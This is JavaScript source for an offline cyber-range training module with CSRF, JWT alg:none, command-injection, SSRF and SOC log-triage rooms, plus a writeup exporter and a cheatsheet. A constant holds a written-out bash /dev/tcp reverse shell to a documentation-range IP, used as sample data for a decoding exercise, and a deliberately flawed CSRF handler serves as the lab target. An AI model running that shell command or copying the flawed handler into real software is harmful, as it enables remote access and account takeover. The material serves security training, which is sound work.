/* BLACK STROKE v5 - Phase 4: Expansion Rooms, Boss Mission, JSON Builder, Writeup Exporter, Daily Drill, F1 Cheatsheet */
(function () {
  "use strict";

  var STATE_KEY = "bs_p4_state_v1";
  var CUSTOM_KEY = "bs_p4_custom_rooms_v1";
  var BOSS_SECS = 900;

  function isLabsPage() {
    return /(?:^|[\\/])labs\.html$/i.test(location.pathname || "") || /cyber\s*range|labs/i.test(document.title || "");
  }
  function lsGet(k) { try { return localStorage.getItem(k); } catch (e) { return null; } }
  function lsSet(k, v) { try { localStorage.setItem(k, v); } catch (e) {} }
  function safeJson(s, fb) { try { return s ? JSON.parse(s) : fb; } catch (e) { return fb; } }
  function escHtml(s) {
    return String(s == null ? "" : s)
      .replace(/&/g, "&amp;").replace(/</g, "&lt;")
      .replace(/>/g, "&gt;").replace(/"/g, "&quot;")
      .replace(/'/g, "&#39;");
  }
  function pad2(n) { return n < 10 ? ("0" + n) : String(n); }
  function dateKey(offsetDays) {
    var d = new Date();
    if (offsetDays) d.setDate(d.getDate() + offsetDays);
    return d.getFullYear() + "-" + pad2(d.getMonth() + 1) + "-" + pad2(d.getDate());
  }
  function fmtClock(sec) {
    var s = Math.max(0, Math.floor(sec));
    return pad2(Math.floor(s / 60)) + ":" + pad2(s % 60);
  }
  function makeFlag(tag) { return String.fromCharCode(66, 83, 123) + tag + "}"; }
  function b64uEnc(str) { return btoa(str).replace(/\+/g, "-").replace(/\//g, "_").replace(/=+$/, ""); }

  function copyText(txt, btn) {
    var orig = btn ? btn.textContent : "";
    function done(ok) {
      if (!btn) return;
      btn.textContent = ok ? "COPIED!" : "COPY FAILED";
      setTimeout(function () { btn.textContent = orig; }, 1400);
    }
    if (navigator.clipboard && navigator.clipboard.writeText) {
      navigator.clipboard.writeText(txt).then(function () { done(true); }, fallbackCopy);
    } else {
      fallbackCopy();
    }
    function fallbackCopy() {
      try {
        var ta = document.createElement("textarea");
        ta.value = txt;
        ta.style.position = "fixed";
        ta.style.left = "-9999px";
        document.body.appendChild(ta);
        ta.select();
        var ok = document.execCommand("copy");
        document.body.removeChild(ta);
        done(ok);
      } catch (e) { done(false); }
    }
  }

  function downloadText(filename, text) {
    try {
      var blob = new Blob([text], { type: "text/plain;charset=utf-8" });
      var url = URL.createObjectURL(blob);
      var a = document.createElement("a");
      a.href = url;
      a.download = filename;
      document.body.appendChild(a);
      a.click();
      document.body.removeChild(a);
      setTimeout(function () { URL.revokeObjectURL(url); }, 1500);
    } catch (e) {}
  }

  function defaultState() {
    return {
      solved: {},
      xp: 0,
      streak: 0,
      bestStreak: 0,
      lastDrillDate: "",
      boss: { started: false, running: false, remaining: BOSS_SECS, stage: 1, hints: {}, complete: false, score: 0, rank: "" }
    };
  }
  var state = safeJson(lsGet(STATE_KEY), null) || defaultState();
  if (!state.solved) state.solved = {};
  if (!state.boss) state.boss = defaultState().boss;
  if (!state.boss.hints) state.boss.hints = {};
  var customRooms = safeJson(lsGet(CUSTOM_KEY), []);
  if (!Array.isArray(customRooms)) customRooms = [];

  function saveState() { lsSet(STATE_KEY, JSON.stringify(state)); }
  function saveCustom() { lsSet(CUSTOM_KEY, JSON.stringify(customRooms)); }

  function bumpStreak() {
    var today = dateKey(0);
    var yest = dateKey(-1);
    if (state.lastDrillDate === today) return;
    if (state.lastDrillDate === yest) state.streak = (state.streak || 0) + 1;
    else state.streak = 1;
    state.lastDrillDate = today;
    if (state.streak > (state.bestStreak || 0)) state.bestStreak = state.streak;
  }

  function markRoomSolved(id, xpReward, meta) {
    if (!state.solved[id]) {
      state.solved[id] = {
        at: dateKey(0),
        xp: xpReward,
        steps: (meta && meta.steps) || "",
        payload: (meta && meta.payload) || ""
      };
      state.xp = (state.xp || 0) + xpReward;
    }
    bumpStreak();
    saveState();
    updateDeckStats();
  }

  var REV_SHELL_PLAIN = "bash -i >& /dev/tcp/198.51.100.77/4444 0>&1";
  var REV_SHELL_B64 = btoa(REV_SHELL_PLAIN);
  var INIT_JWT_HDR = '{\n  "alg": "HS256",\n  "typ": "JWT"\n}';
  var INIT_JWT_PAY = '{\n  "sub": "guest",\n  "role": "user"\n}';

  var ROOM_META = [
    {
      id: "w1_csrf", track: "WEB", title: "CSRF Token Bypass", diff: "MED", xp: 150,
      obj: "Bypass weak CSRF token validation on POST /account/email to update the account email without a valid session token.",
      mitigation: "Reject missing or empty CSRF tokens server-side (if (!req.csrf || req.csrf !== sess.csrf) return 403;) and set SameSite=Lax/Strict cookies.",
      takeaway: "Conditional validation that only checks a token when it is present leaves endpoints wide open when callers omit the field."
    },
    {
      id: "w2_jwt", track: "WEB", title: "JWT alg:none Tampering", diff: "MED", xp: 175,
      obj: "Exploit an RFC 7519 Unsecured JWT implementation by setting alg to none, escalating role to admin, and stripping the signature.",
      mitigation: "Explicitly allow-list signing algorithms server-side (e.g., HS256/RS256 only), reject alg:none, and always verify signatures using a strong secret or public key.",
      takeaway: "Never trust the token header to decide whether or how signature verification runs."
    },
    {
      id: "w3_cmdi", track: "WEB", title: "Command Injection (/ping)", diff: "MED", xp: 150,
      obj: "Chain shell commands inside the unsanitized /ping?ip= diagnostic input to locate and read the secret flag file.",
      mitigation: "Validate IP inputs strictly against an IPv4/hostname allow-list and invoke binaries using parameterized argv arrays without spawning a shell.",
      takeaway: "Shell metacharacters (;, &&, |) turn raw string concatenation into arbitrary command execution."
    },
    {
      id: "w4_ssrf", track: "WEB", title: "SSRF Cloud Metadata", diff: "HARD", xp: 200,
      obj: "Bypass a naive localhost blacklist on /fetch?url= to query the EC2 IMDSv1 link-local endpoint (169.254.169.254) and retrieve the IAM role credentials.",
      mitigation: "Enforce IMDSv2 (session token required via PUT with X-aws-ec2-metadata-token-ttl-seconds), block link-local CIDRs (169.254.0.0/16) after DNS resolution, and use URL allow-lists.",
      takeaway: "Blocking only localhost misses cloud metadata services listening on link-local address 169.254.169.254."
    },
    {
      id: "s1_dns", track: "SOC", title: "DNS Beaconing Intervals", diff: "MED", xp: 150,
      obj: "Analyze DNS query logs to identify the compromised internal IP, C2 domain, and exact periodic beacon interval in seconds.",
      mitigation: "Block outbound DNS to unknown resolvers, sinkhole the C2 domain, isolate the host, and monitor inter-arrival variance for low-jitter periodic beacons.",
      takeaway: "Automated malware implants check in on steady intervals that stand out clearly against noisy human browsing."
    },
    {
      id: "s2_kerb", track: "SOC", title: "Kerberoasting Log Triage", diff: "HARD", xp: 200,
      obj: "Inspect Windows Security Event ID 4769 logs to spot the RC4-downgraded (0x17) TGS request, attacking user, and targeted SPN.",
      mitigation: "Disable RC4 (enforce AES 0x11/0x12 only), use gMSAs or 25+ char service passwords, and alert on every 0x17 event.",
      takeaway: "Event ID 4769 with Ticket Encryption Type 0x17 (RC4) is a classic Kerberoasting indicator."
    },
    {
      id: "s3_cron", track: "SOC", title: "Malicious Cron Persistence", diff: "MED", xp: 150,
      obj: "Audit Linux crontab entries to detect an unauthorized persistence job running out of a hidden /tmp directory and determine its cadence.",
      mitigation: "Alert on writes to /etc/cron*, monitor execution from /tmp or /dev/shm, remove the rogue job, and inspect the referenced script before deleting for IOCs.",
      takeaway: "Hidden dotfiles in /tmp scheduled with */5 cron cadence are a frequent Linux post-exploitation persistence pattern."
    },
    {
      id: "s4_revshell", track: "SOC", title: "Encoded Reverse Shell", diff: "MED", xp: 150,
      obj: "Decode a Base64-obfuscated bash command from an auditd alert to extract the attacker C2 IP address and port.",
      mitigation: "Alert on base64 decode piped straight into sh/bash, restrict outbound egress ports, and collect full command-line auditing via auditd or eBPF.",
      takeaway: "Piping base64 -d directly into bash hides /dev/tcp reverse shells from naive literal string signatures."
    }
  ];

  function getRoomMeta(id) {
    for (var i = 0; i < ROOM_META.length; i++) if (ROOM_META[i].id === id) return ROOM_META[i];
    return null;
  }

  function buildWriteupMd(opts) {
    return [
      "# " + (opts.title || "BlackStroke Room"),
      "",
      "- **Platform:** BlackStroke Cyber Range (Offline v5)",
      "- **Category:** " + (opts.track || "LAB"),
      "- **Difficulty:** " + (opts.diff || "MED"),
      "- **Date Solved:** " + (opts.at || dateKey(0)),
      "- **XP Earned:** " + (opts.xp || 0),
      "",
      "## Objective",
      opts.obj || "Identify and exploit or triage the target issue, then document the fix.",
      "",
      "## Steps & Analysis",
      opts.steps || "1. Inspected the target inputs/logs.\n2. Isolated the root flaw or anomaly.\n3. Verified exploitation or triage result.",
      "",
      "## Payload / Key IOCs",
      "```text",
      opts.payload || "<record exact payload, event ID, IP, or line here>",
      "```",
      "",
      "## Mitigation / Hardening",
      opts.mitigation || "Validate all untrusted inputs, enforce least privilege, and enable detailed audit logging.",
      "",
      "## Key Takeaway",
      opts.takeaway || "Document what signal tipped you off so you spot it faster in live CTFs and SOC triage."
    ].join("\n");
  }

  function buildBossWriteupMd() {
    var r = state.boss.rank || "C";
    var s = state.boss.score || 0;
    var usedHints = Object.keys(state.boss.hints || {}).length;
    return [
      "# Boss Mission: Operation Iron Ledger",
      "",
      "- **Platform:** BlackStroke Cyber Range (Offline v5)",
      "- **Category:** Multi-Stage (PCAP -> Web -> Audit -> Synthesis)",
      "- **Date Solved:** " + dateKey(0),
      "- **Final Score:** " + s + " XP (Rank: " + r + ", Hints Used: " + usedHints + ")",
      "- **Time Remaining:** " + fmtClock(state.boss.remaining),
      "",
      "## Stage Breakdown",
      "1. **PCAP Leak:** Extracted debug staging endpoint `/internal/ops/token` and fragment 1 from captured HTTP traffic.",
      "2. **Web Bypass:** Forged an RFC 7519 Unsecured JWT (`alg: none`, `role: admin`, empty signature) against `/internal/ops/token` to retrieve `vault_auth.c` and fragment 2.",
      "3. **Code Audit:** Flagged the format string bug (`printf(buf);` on line 9) and replaced `gets(user);` with `fgets(user, sizeof(user), stdin);` to recover fragment 3.",
      "4. **Final Synthesis:** Combined fragments 1, 2, and 3 to complete the operation.",
      "",
      "## Key Mitigations",
      "- Remove debug headers (`X-Debug-Hint`) from production responses.",
      "- Explicitly allow-list JWT signing algorithms and reject `alg: none`.",
      "- Replace `gets`/`strcpy` with bounded calls (`fgets`/`strncpy`) and never pass user input directly as a `printf` format string."
    ].join("\n");
  }

  function injectStyles() {
    if (document.getElementById("bs-p4-style")) return;
    var st = document.createElement("style");
    st.id = "bs-p4-style";
    st.textContent =
      "[data-bs-p4]{box-sizing:border-box;font-family:Consolas,'JetBrains Mono',ui-monospace,monospace;}" +
      "#bs-p4-deck{margin:12px 16px 14px 16px;border:1px solid rgba(251,191,36,.34);border-radius:12px;background:linear-gradient(155deg,rgba(10,14,22,.96),rgba(16,18,28,.96));color:#e6f3f5;box-shadow:0 12px 34px rgba(0,0,0,.46);overflow:hidden;position:relative;z-index:9;}" +
      ".bs-p4-top{padding:11px 14px;border-bottom:1px solid rgba(255,255,255,.09);display:flex;flex-wrap:wrap;gap:10px;align-items:center;justify-content:space-between;background:rgba(0,0,0,.24);}" +
      ".bs-p4-drill{padding:10px 14px;border-bottom:1px solid rgba(255,255,255,.08);display:flex;flex-wrap:wrap;gap:10px;align-items:center;justify-content:space-between;background:linear-gradient(90deg,rgba(0,255,156,.08),rgba(56,189,248,.05));}" +
      ".bs-p4-tabs{display:flex;flex-wrap:wrap;gap:6px;align-items:center;}" +
      ".bs-p4-tab{appearance:none;cursor:pointer;padding:6px 11px;border-radius:8px;border:1px solid rgba(255,255,255,.16);background:rgba(255,255,255,.04);color:#9bb8c4;font-size:11px;font-weight:700;letter-spacing:.06em;font-family:inherit;}" +
      ".bs-p4-tab:hover{border-color:#22d3ee;color:#fff;}" +
      ".bs-p4-tab.active{border-color:#fbbf24;background:rgba(251,191,36,.15);color:#fde68a;}" +
      ".bs-p4-btn{appearance:none;cursor:pointer;padding:5px 10px;border-radius:7px;border:1px solid rgba(34,211,238,.38);background:rgba(14,28,38,.94);color:#ccf0f8;font-size:11px;font-weight:600;font-family:inherit;letter-spacing:.04em;}" +
      ".bs-p4-btn:hover{border-color:#22d3ee;background:rgba(34,211,238,.18);}" +
      ".bs-p4-btn.em{border-color:rgba(0,255,156,.46);color:#9affd7;}" +
      ".bs-p4-btn.em:hover{border-color:#00ff9c;background:rgba(0,255,156,.16);}" +
      ".bs-p4-btn.gd{border-color:rgba(251,191,36,.52);color:#fde68a;}" +
      ".bs-p4-btn.cr{border-color:rgba(251,113,133,.52);color:#fecdd3;}" +
      ".bs-p4-btn:disabled{opacity:.42;cursor:not-allowed;}" +
      ".bs-p4-body{padding:14px;}" +
      ".bs-p4-pane{display:none;}.bs-p4-pane.active{display:block;}" +
      ".bs-p4-grid{display:grid;grid-template-columns:repeat(auto-fit,minmax(235px,1fr));gap:10px;margin-bottom:12px;}" +
      ".bs-p4-card{padding:11px;border-radius:9px;border:1px solid rgba(255,255,255,.12);background:rgba(6,11,18,.82);cursor:pointer;transition:border-color .15s ease;}" +
      ".bs-p4-card:hover,.bs-p4-card.sel{border-color:#22d3ee;}" +
      ".bs-p4-card.done{border-color:rgba(0,255,156,.5);}" +
      ".bs-p4-badge{display:inline-block;padding:2px 7px;border-radius:999px;font-size:9px;font-weight:700;letter-spacing:.08em;border:1px solid;}" +
      ".bs-p4-badge.MED{color:#38bdf8;background:rgba(56,189,248,.12);border-color:rgba(56,189,248,.42);}" +
      ".bs-p4-badge.HARD{color:#fb7185;background:rgba(251,113,133,.14);border-color:rgba(251,113,133,.48);}" +
      ".bs-p4-badge.EASY{color:#00ff9c;background:rgba(0,255,156,.12);border-color:rgba(0,255,156,.42);}" +
      ".bs-p4-badge.OK{color:#00ff9c;background:rgba(0,255,156,.16);border-color:rgba(0,255,156,.55);}" +
      ".bs-p4-badge.GOLD{color:#fde68a;background:rgba(251,191,36,.15);border-color:rgba(251,191,36,.48);}" +
      ".bs-p4-ws{padding:13px;border-radius:10px;border:1px solid rgba(34,211,238,.28);background:rgba(5,9,15,.92);}" +
      ".bs-p4-row{display:flex;flex-wrap:wrap;gap:8px;align-items:center;margin:8px 0;}" +
      ".bs-p4-inp,.bs-p4-sel,.bs-p4-ta{padding:6px 9px;border-radius:6px;border:1px solid rgba(255,255,255,.18);background:#05090e;color:#e6f6f2;font-size:11px;font-family:inherit;outline:none;}" +
      ".bs-p4-inp:focus,.bs-p4-sel:focus,.bs-p4-ta:focus{border-color:#22d3ee;}" +
      ".bs-p4-term{margin:8px 0;padding:10px;border-radius:7px;background:#04080c;border:1px solid rgba(255,255,255,.12);color:#9df7cf;font-size:11px;line-height:1.5;white-space:pre-wrap;word-break:break-word;max-height:240px;overflow:auto;}" +
      ".bs-p4-table{width:100%;border-collapse:collapse;font-size:11px;margin:8px 0;}" +
      ".bs-p4-table th,.bs-p4-table td{padding:5px 7px;border-bottom:1px solid rgba(255,255,255,.08);text-align:left;vertical-align:top;}" +
      ".bs-p4-table th{color:#7ccde0;font-weight:700;}" +
      ".bs-p4-cron{padding:6px 8px;margin:4px 0;border-radius:6px;border:1px solid rgba(255,255,255,.1);background:#070d14;cursor:pointer;font-size:11px;color:#cfe7ee;}" +
      ".bs-p4-cron:hover{border-color:#22d3ee;}" +
      ".bs-p4-cron.pick{border-color:#fb7185;background:rgba(251,113,133,.14);color:#fecdd3;}" +
      ".bs-p4-msg{margin-top:8px;padding:8px 10px;border-radius:7px;font-size:11px;line-height:1.45;border:1px solid rgba(255,255,255,.12);background:rgba(255,255,255,.04);}" +
      ".bs-p4-msg.ok{border-color:rgba(0,255,156,.5);background:rgba(0,255,156,.11);color:#bbf7d0;}" +
      ".bs-p4-msg.bad{border-color:rgba(251,113,133,.5);background:rgba(251,113,133,.12);color:#fecdd3;}" +
      ".bs-p4-msg.hint{border-color:rgba(251,191,36,.48);background:rgba(251,191,36,.1);color:#fde68a;}" +
      ".bs-p4-muted{color:#88a8b5;font-size:11px;}" +
      ".bs-p4-cols2{display:grid;grid-template-columns:repeat(auto-fit,minmax(240px,1fr));gap:10px;}" +
      ".bs-p4-stage{padding:11px;border-radius:8px;border:1px solid rgba(255,255,255,.1);background:rgba(8,14,22,.86);margin-bottom:10px;}" +
      ".bs-p4-stage.lock{opacity:.52;pointer-events:none;}" +
      ".bs-p4-stage.open{border-color:rgba(251,191,36,.5);}" +
      ".bs-p4-stage.done{border-color:rgba(0,255,156,.48);}" +
      "#bs-p4-cs-bg{position:fixed;inset:0;background:rgba(2,6,11,.82);backdrop-filter:blur(4px);z-index:999998;display:none;align-items:center;justify-content:center;padding:18px;}" +
      "#bs-p4-cs-bg.open{display:flex;}" +
      "#bs-p4-cs{width:min(960px,96vw);max-height:88vh;overflow:auto;border:1px solid rgba(34,211,238,.45);border-radius:12px;background:#070d15;color:#e3f5f8;box-shadow:0 24px 64px rgba(0,0,0,.72);padding:16px;}" +
      ".bs-p4-cs-grid{display:grid;grid-template-columns:repeat(auto-fit,minmax(250px,1fr));gap:12px;margin-top:10px;}" +
      ".bs-p4-cs-box{padding:10px 12px;border-radius:9px;border:1px solid rgba(255,255,255,.12);background:rgba(12,20,30,.75);font-size:11px;line-height:1.58;}" +
      ".bs-p4-cs-box h4{margin:0 0 6px 0;color:#00ff9c;font-size:11px;letter-spacing:.08em;}" +
      ".bs-p4-cs-box code{color:#67e8f9;background:rgba(34,211,238,.1);padding:1px 4px;border-radius:4px;}";
    (document.head || document.documentElement).appendChild(st);
  }

  function mountCheatsheet() {
    if (document.getElementById("bs-p4-cs-bg")) return;
    var bg = document.createElement("div");
    bg.id = "bs-p4-cs-bg";
    bg.setAttribute("data-bs-p4", "1");
    bg.innerHTML =
      "<div id='bs-p4-cs'>" +
        "<div class='bs-p4-row' style='justify-content:space-between;margin-top:0;'>" +
          "<strong style='font-size:13px;color:#fde68a;letter-spacing:.08em;'>BLACKSTROKE // QUICK CHEATSHEET</strong>" +
          "<div class='bs-p4-row' style='margin:0;'>" +
            "<span class='bs-p4-muted'>Toggle: F1 or ? &nbsp;|&nbsp; Close: Esc</span>" +
            "<button type='button' class='bs-p4-btn cr' id='bs-p4-cs-close'>CLOSE</button>" +
          "</div>" +
        "</div>" +
        "<div class='bs-p4-cs-grid'>" +
          "<div class='bs-p4-cs-box'><h4>LINUX CLI FLAGS</h4>" +
            "<div><code>ls -la</code> list all incl. dotfiles &amp; perms</div>" +
            "<div><code>grep -rn \"str\" .</code> recursive line-numbered search</div>" +
            "<div><code>find / -name \"*flag*\" 2&gt;/dev/null</code> quiet search</div>" +
            "<div><code>base64 -d</code> decode Base64 from stdin</div>" +
            "<div><code>strings file</code> pull readable ASCII strings</div>" +
            "<div><code>crontab -l</code> view current user cron jobs</div>" +
            "<div><code>ps aux</code> list all running processes</div>" +
            "<div><code>chmod +x file</code> mark script executable</div>" +
            "<div><code>cat -n file</code> print with line numbers</div>" +
          "</div>" +
          "<div class='bs-p4-cs-box'><h4>HTTP STATUS CODES</h4>" +
            "<div><code>200 OK</code> request succeeded</div>" +
            "<div><code>204 No Content</code> ok, empty body</div>" +
            "<div><code>301 / 302</code> permanent / temp redirect</div>" +
            "<div><code>400 Bad Request</code> malformed syntax</div>" +
            "<div><code>401 Unauthorized</code> login / token missing</div>" +
            "<div><code>403 Forbidden</code> denied (CSRF/ACL/role)</div>" +
            "<div><code>404 Not Found</code> path missing</div>" +
            "<div><code>405 Method Not Allowed</code> wrong HTTP verb</div>" +
            "<div><code>429 Too Many Req</code> rate limited</div>" +
            "<div><code>500 / 502 / 503</code> server / gateway error</div>" +
          "</div>" +
          "<div class='bs-p4-cs-box'><h4>SHORTCUTS &amp; QUICK HITS</h4>" +
            "<div><code>F1</code> / <code>?</code> toggle this cheatsheet</div>" +
            "<div><code>Alt+O</code> open ops / operative shortcut</div>" +
            "<div><code>Alt+P</code> quick command / palette jump</div>" +
            "<div><code>`</code> toggle quick console/terminal</div>" +
            "<div><code>Ctrl+K</code> quick search focus</div>" +
            "<div style='margin-top:6px;border-top:1px solid rgba(255,255,255,.1);padding-top:6px;'>" +
              "<div><code>4769 + 0x17</code> Kerberoasting RC4 TGS-REQ</div>" +
              "<div><code>169.254.169.254</code> cloud IMDS metadata IP</div>" +
              "<div><code>alg: none</code> unsecured JWT (trailing dot)</div>" +
              "<div><code>fgets / snprintf</code> safe C buffer bounds</div>" +
            "</div>" +
          "</div>" +
        "</div>" +
      "</div>";
    document.body.appendChild(bg);
    if (!document.getElementById("bs-p4-fab-style")) {
      var fst = document.createElement("style");
      fst.id = "bs-p4-fab-style";
      fst.textContent =
        "#bs-p4-cs-fab{position:fixed;right:18px;bottom:18px;z-index:999997;display:inline-flex;align-items:center;gap:7px;padding:8px 13px;border-radius:999px;border:1px solid rgba(34,211,238,.55);background:rgba(7,13,21,.94);color:#ccf0f8;font-family:Consolas,'JetBrains Mono',ui-monospace,monospace;font-size:11px;font-weight:700;letter-spacing:.06em;cursor:pointer;box-shadow:0 8px 24px rgba(0,0,0,.55);backdrop-filter:blur(6px);transition:transform .15s ease,border-color .15s ease,box-shadow .15s ease;}" +
        "#bs-p4-cs-fab:hover{border-color:#fde68a;color:#fff;transform:translateY(-2px);box-shadow:0 12px 28px rgba(0,0,0,.68);}" +
        "#bs-p4-cs-fab .bs-fab-k{padding:1px 5px;border-radius:4px;border:1px solid rgba(251,191,36,.5);background:rgba(251,191,36,.15);color:#fde68a;font-size:10px;}" +
        "@media print{#bs-p4-cs-fab{display:none!important;}}";
      (document.head || document.documentElement).appendChild(fst);
    }
    if (!document.getElementById("bs-p4-cs-fab")) {
      var fab = document.createElement("button");
      fab.id = "bs-p4-cs-fab";
      fab.type = "button";
      fab.setAttribute("data-bs-p4", "1");
      fab.setAttribute("aria-label", "Open quick cheatsheet (F1 or ?)");
      fab.title = "Quick Cheatsheet (Press F1 or ?)";
      fab.innerHTML = "<span>CHEATSHEET</span><span class='bs-fab-k'>F1 / ?</span>";
      fab.onclick = function () { bg.classList.toggle("open"); };
      document.body.appendChild(fab);
    }

    document.getElementById("bs-p4-cs-close").onclick = function () { bg.classList.remove("open"); };
    bg.addEventListener("click", function (e) { if (e.target === bg) bg.classList.remove("open"); });

    document.addEventListener("keydown", function (e) {
      var bgEl = document.getElementById("bs-p4-cs-bg");
      if (!bgEl) return;
      if (e.key === "Escape" && bgEl.classList.contains("open")) { bgEl.classList.remove("open"); return; }
      if (e.key === "F1") { e.preventDefault(); bgEl.classList.toggle("open"); return; }
      if (e.key === "?" && !e.ctrlKey && !e.altKey && !e.metaKey) {
        var t = e.target;
        var typing = t && (/^(INPUT|TEXTAREA|SELECT)$/i.test(t.tagName) || t.isContentEditable || (t.closest && t.closest(".CodeMirror")));
        if (typing) return;
        e.preventDefault();
        bgEl.classList.toggle("open");
      }
    });
  }

  var activeTab = "web";
  var activeRoomId = "w1_csrf";
  var bossTick = null;

  function renderWriteupBar(roomMeta, container) {
    var rec = state.solved[roomMeta.id];
    var wrap = document.createElement("div");
    wrap.className = "bs-p4-row";
    wrap.style.marginTop = "10px";
    var btnCopy = document.createElement("button");
    btnCopy.type = "button";
    btnCopy.className = "bs-p4-btn em";
    btnCopy.textContent = "COPY WRITEUP (.md)";
    var btnDl = document.createElement("button");
    btnDl.type = "button";
    btnDl.className = "bs-p4-btn";
    btnDl.textContent = "DOWNLOAD .md";
    var mdText = buildWriteupMd({
      title: roomMeta.title, track: roomMeta.track, diff: roomMeta.diff,
      xp: roomMeta.xp, at: rec ? rec.at : dateKey(0), obj: roomMeta.obj,
      steps: rec && rec.steps ? rec.steps : "",
      payload: rec && rec.payload ? rec.payload : "",
      mitigation: roomMeta.mitigation, takeaway: roomMeta.takeaway
    });
    btnCopy.onclick = function () { copyText(mdText, btnCopy); };
    btnDl.onclick = function () { downloadText(roomMeta.id + "-writeup.md", mdText); };
    wrap.appendChild(btnCopy);
    wrap.appendChild(btnDl);
    container.appendChild(wrap);
  }

  function renderRoomCards(track, hostId) {
    var grid = document.getElementById(hostId);
    if (!grid) return;
    var items = ROOM_META.filter(function (r) { return r.track === track; });
    var html = "";
    for (var i = 0; i < items.length; i++) {
      var r = items[i];
      var done = !!state.solved[r.id];
      var sel = activeRoomId === r.id;
      html += "<div class='bs-p4-card" + (done ? " done" : "") + (sel ? " sel" : "") + "' data-p4-pick='" + r.id + "'>" +
        "<div class='bs-p4-row' style='justify-content:space-between;margin:0 0 5px 0;'>" +
          "<span class='bs-p4-badge " + (done ? "OK" : r.diff) + "'>" + (done ? "SOLVED" : r.diff) + "</span>" +
          "<span class='bs-p4-muted'>" + r.xp + " XP</span>" +
        "</div>" +
        "<strong style='font-size:12px;color:#fff;'>" + escHtml(r.title) + "</strong>" +
      "</div>";
    }
    grid.innerHTML = html;
    var cards = grid.querySelectorAll("[data-p4-pick]");
    for (var c = 0; c < cards.length; c++) {
      cards[c].onclick = function () {
        activeRoomId = this.getAttribute("data-p4-pick");
        if (track === "WEB") renderWebPane();
        else renderSocPane();
      };
    }
  }

  function renderWebPane() {
    if (!activeRoomId || activeRoomId.charAt(0) !== "w") activeRoomId = "w1_csrf";
    renderRoomCards("WEB", "bs-p4-web-grid");
    var ws = document.getElementById("bs-p4-web-ws");
    if (!ws) return;
    var m = getRoomMeta(activeRoomId);
    var done = state.solved[m.id];
    var hdr = "<div class='bs-p4-row' style='justify-content:space-between;margin-top:0;'>" +
      "<strong style='color:#fff;font-size:13px;'>" + escHtml(m.title) + " (" + m.xp + " XP)</strong>" +
      "<span class='bs-p4-badge " + (done ? "OK" : m.diff) + "'>" + (done ? "COMPLETE" : m.diff) + "</span></div>" +
      "<div class='bs-p4-muted' style='margin-bottom:8px;'>" + escHtml(m.obj) + "</div>";

    if (m.id === "w1_csrf") {
      ws.innerHTML = hdr +
        "<div class='bs-p4-term'>Server Check (buggy handler):\nif (req.body.csrf_token &amp;&amp; req.body.csrf_token !== session.csrf) {\n  return res.status(403).send(\"Invalid CSRF token\");\n}\nupdateEmail(req.body.email);</div>" +
        "<div class='bs-p4-row'>" +
          "<label class='bs-p4-muted'>POST /account/email &rarr; email:</label>" +
          "<input id='p4-w1-email' class='bs-p4-inp' value='attacker@evil.local' style='width:190px;' />" +
          "<label class='bs-p4-muted'>csrf_token:</label>" +
          "<input id='p4-w1-tok' class='bs-p4-inp' value='wrong_token_123' style='width:155px;' />" +
          "<button type='button' class='bs-p4-btn em' id='p4-w1-send'>SEND REQUEST</button>" +
          "<button type='button' class='bs-p4-btn gd' id='p4-w1-hint'>HINT</button>" +
        "</div><div id='p4-w1-out'></div>";
      document.getElementById("p4-w1-hint").onclick = function () {
        document.getElementById("p4-w1-out").innerHTML = "<div class='bs-p4-msg hint'>Look at the if-condition: when csrf_token is completely empty (blank), the check is skipped!</div>";
      };
      document.getElementById("p4-w1-send").onclick = function () {
        var em = document.getElementById("p4-w1-email").value.trim();
        var tk = document.getElementById("p4-w1-tok").value.trim();
        var out = document.getElementById("p4-w1-out");
        if (!em || em.indexOf("@") < 1) { out.innerHTML = "<div class='bs-p4-msg bad'>400 Bad Request: Provide a valid email address.</div>"; return; }
        if (tk !== "") { out.innerHTML = "<div class='bs-p4-msg bad'>403 Forbidden: Invalid CSRF token '" + escHtml(tk) + "'.</div>"; return; }
        var fl = makeFlag("csrf_empty_token_bypass");
        markRoomSolved(m.id, m.xp, {
          steps: "1. Read server check requiring csrf_token comparison only if truthy.\n2. Sent POST /account/email with blank csrf_token.\n3. Updated victim email to " + em + ".",
          payload: "POST /account/email\nemail=" + em + "&csrf_token="
        });
        out.innerHTML = "<div class='bs-p4-msg ok'>200 OK! Validation bypassed because csrf_token was empty. Flag: <strong>" + escHtml(fl) + "</strong></div>";
        renderRoomCards("WEB", "bs-p4-web-grid");
      };
      renderWriteupBar(m, ws);
      return;
    }

    if (m.id === "w2_jwt") {
      ws.innerHTML = hdr +
        "<div class='bs-p4-cols2'>" +
          "<div><div class='bs-p4-muted'>Header JSON:</div><textarea id='p4-w2-hdr' class='bs-p4-ta' rows='5' style='width:100%;'>" + escHtml(INIT_JWT_HDR) + "</textarea></div>" +
          "<div><div class='bs-p4-muted'>Payload JSON:</div><textarea id='p4-w2-pay' class='bs-p4-ta' rows='5' style='width:100%;'>" + escHtml(INIT_JWT_PAY) + "</textarea></div>" +
        "</div>" +
        "<div class='bs-p4-row'>" +
          "<label class='bs-p4-muted'><input type='checkbox' id='p4-w2-strip' /> Strip signature (keep trailing dot)</label>" +
          "<button type='button' class='bs-p4-btn em' id='p4-w2-send'>FORGE &amp; SEND TO /api/admin</button>" +
          "<button type='button' class='bs-p4-btn gd' id='p4-w2-hint'>HINT</button>" +
        "</div>" +
        "<div class='bs-p4-term' id='p4-w2-tok'></div><div id='p4-w2-out'></div>";
      function refreshJwt() {
        var box = document.getElementById("p4-w2-tok");
        try {
          var h = JSON.parse(document.getElementById("p4-w2-hdr").value);
          var p = JSON.parse(document.getElementById("p4-w2-pay").value);
          var sig = document.getElementById("p4-w2-strip").checked ? "" : "demoHmacSigX9a";
          var tok = b64uEnc(JSON.stringify(h)) + "." + b64uEnc(JSON.stringify(p)) + "." + sig;
          box.textContent = "Authorization: Bearer " + tok;
          return { h: h, p: p, sig: sig, tok: tok };
        } catch (e) { box.textContent = "Invalid JSON in Header or Payload."; return null; }
      }
      document.getElementById("p4-w2-hdr").oninput = refreshJwt;
      document.getElementById("p4-w2-pay").oninput = refreshJwt;
      document.getElementById("p4-w2-strip").onchange = refreshJwt;
      refreshJwt();
      document.getElementById("p4-w2-hint").onclick = function () {
        document.getElementById("p4-w2-out").innerHTML = "<div class='bs-p4-msg hint'>Change \"alg\" to \"none\", change \"role\" to \"admin\", and check \"Strip signature\" (RFC 7519 Unsecured JWT ends with a trailing dot).</div>";
      };
      document.getElementById("p4-w2-send").onclick = function () {
        var parsed = refreshJwt();
        var out = document.getElementById("p4-w2-out");
        if (!parsed) { out.innerHTML = "<div class='bs-p4-msg bad'>Fix your JSON syntax first.</div>"; return; }
